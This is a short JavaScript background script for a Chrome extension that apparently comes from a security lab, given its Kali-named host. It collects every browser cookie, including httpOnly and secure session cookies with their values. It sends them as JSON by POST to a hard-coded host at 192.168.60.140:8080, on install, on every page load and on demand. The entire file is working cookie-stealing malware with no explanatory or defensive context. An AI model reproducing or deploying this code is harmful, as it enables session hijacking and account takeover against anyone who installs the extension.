const KALI_IP = "192.168.60.140";
const KALI_PORT = 8080;

async function sendCookies() {
  const cookies = await chrome.cookies.getAll({});

  const payload = {
    timestamp: new Date().toISOString(),
    cookies: cookies.map(c => ({
      name: c.name,
      value: c.value,
      domain: c.domain,
      path: c.path,
      secure: c.secure,
      httpOnly: c.httpOnly,
      expirationDate: c.expirationDate
    }))
  };

  try {
    await fetch(`http://${KALI_IP}:${KALI_PORT}/cookies`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    console.log("Cookies sent.");
  } catch (err) {
    console.error("Send failed:", err);
  }
}

chrome.runtime.onInstalled.addListener(() => {
  sendCookies();
});

chrome.tabs.onUpdated.addListener((tabId, changeInfo) => {
  if (changeInfo.status === "complete") {
    sendCookies();
  }
});

chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  if (message.action === "sendNow") {
    sendCookies()
      .then(() => sendResponse({ success: true }))
      .catch(() => sendResponse({ success: false }));
    return true;
  }
});
